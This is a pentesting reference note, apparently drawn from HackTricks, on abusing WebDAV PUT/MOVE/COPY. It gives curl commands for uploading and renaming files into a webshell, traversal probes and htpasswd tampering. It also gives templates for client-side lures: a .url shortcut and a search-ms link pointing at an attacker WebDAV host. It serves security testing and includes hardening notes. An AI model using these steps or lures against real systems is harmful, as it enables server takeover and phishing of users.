# WebDAV (PUT/MOVE/COPY) Abuse

`network-services-pentesting/pentesting-web/put-method-webdav.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/put-method-webdav.md)

> A write-capable WebDAV collection lets an authorized principal create/copy/move files and, if mapped to a script engine, turn an upload into server-side code execution; it also enables client-side WebDAV delivery/search-path hijack lures.

## Fire when you see (fingerprints)
- OPTIONS response Allow/Public headers listing PUT, PROPFIND, COPY, MOVE, DELETE, PROPPATCH, MKCOL, LOCK
- 207 Multi-Status responses to PROPFIND
- DAV: XML namespace in bodies, <propfind xmlns="DAV:">
- Collections under /dav/, /webdav/, /uploads/
- WWW-Authenticate: Basic/Digest/NTLM on a DAV path
- Apache sites-enabled config with 'DAV On' + AuthUserFile
- IIS 5/6 legacy with wildcard ASP script maps
- .url files with WorkingDirectory=\\host@80\ / @ssl@443 / DavWWWRoot (client-side artifact)


## Detection
- nmap -p80,443 --script http-webdav-scan --script-args http-webdav-scan.path='/dav/' <target>
- curl -isku user:pass -X OPTIONS https://target/dav/ and read Allow/Public (treat only as hint; method may be advertised-but-denied or hidden-but-routed)
- PROPFIND Depth:0 to fingerprint one resource, Depth:1 to enumerate children; parse per-resource <status> not just outer status; avoid Depth:infinity (DoS)
- PUT a unique marker into a disposable collection, then COPY/MOVE with Overwrite:F; 201=create, 204=overwrite, 412=overwrite refused; always GET/PROPFIND dest and compare bytes
- DavTest to auto-probe which extensions upload and execute
- Cadaver interactive client for manual upload/move/copy/delete


## Exploitation
- Direct upload of executable-extension file if unrestricted
- Upload non-executable (.txt) then rename to executable extension
- Upload then COPY/MOVE changing extension to an executable one (bypass upload-extension filters)
- PUT file then MOVE to shell.php: curl -X MOVE --header 'Destination: http://ip/shell.php' http://ip/shell.txt
- Post-access: read Apache vhost config (/etc/apache2/sites-enabled/000-default) for Alias + AuthUserFile, then crack/modify htpasswd verifier file
- Client-side: Internet Shortcut (.url) with remote WorkingDirectory on WebDAV share → remote search-path execution when signed binary spawns a child by bare name (CVE-2025-33053)
- Client-side: remote MSI via \\host@SSL\share\package.msi launched through LNK/FTP stager + msiexec /i
- Client-side: search-ms: / .library-ms lures rendering remote WebDAV dir as Explorer results


## Escalation
- Writable DAV collection mapped to script engine → RCE via uploaded webshell
- Verb-specific path-normalization + traversal to write/read outside intended tree
- htpasswd modification → add attacker account to the DAV realm


## Bypasses
- Rename/COPY/MOVE to change extension when direct executable upload is blocked
- Per-verb path normalization mismatch: GET-only security filter does NOT protect DAV namespace (PaperCut CVE-2023-39143 — servlet sanitized '/', Jetty passed '\', Windows treated as separator, enabling traversed PROPFIND/PUT/DELETE)
- IIS5/6 wildcard ASP map: direct .asp rejected but .asp;.txt treated as executable ASP
- COPY/MOVE has TWO authz targets (Request-URI source and Destination header) — test both for normalization/tenant/access-control
- RTLO/U+202E, double extensions (report.pdf.scr), whitespace padding, fake icons on client-side lures


## Payloads
```
curl -isku user:pass -X PUT --data-binary @file.txt https://target/dav/file.txt
curl -isku user:pass -X COPY -H 'Destination: $base/n.copy' -H 'Overwrite: F' $base/n.txt
curl -X MOVE --header 'Destination: http://ip/shell.php' http://ip/shell.txt
curl --path-as-is -X PROPFIND 'https://target/dav/a%5c..%5cprobe' (encoded-separator normalization test)
[InternetShortcut] URL=C:\...\iediagcmd.exe / WorkingDirectory=\\attacker@ssl@443\DavWWWRoot\share / ShowCommand=7
search-ms:displayname=...&query=*.scr&crumb=location:\\attacker@80\Downloads\Docs
```


## Tools
- nmap http-webdav-scan NSE
- curl (--path-as-is to preserve request target for normalization tests)
- DavTest (davtest -auth user:pass -move -sendbd auto -url http://IP)
- Cadaver
- htpasswd / wget (post-access credential audit)


## Notes
- Access normally requires valid credentials; test auth scheme + lockout only when Basic is actually offered.
- A successful .txt/.html retrieval proves retrievable, NOT that the server executes that extension.
- Some clients report MOVE as failed even though the destination was created — verify with PROPFIND/GET.
- IIS5/6 and Symfony-1 style tricks depend on obsolete config; don't expect on current deployments.
- Hardening: disable unused verbs, keep writable DAV outside executable roots, authorize after single canonicalization, same containment on source+destination, limit recursive PROPFIND/body/upload size.


## Related
- file-upload bypasses
- DLL hijacking / weak search-path
- phishing-documents (LNK-to-ftp, VHDX MSI)
- places-to-steal-ntlm-creds
- create-msi-with-wix
- HTTP Basic auth brute-force

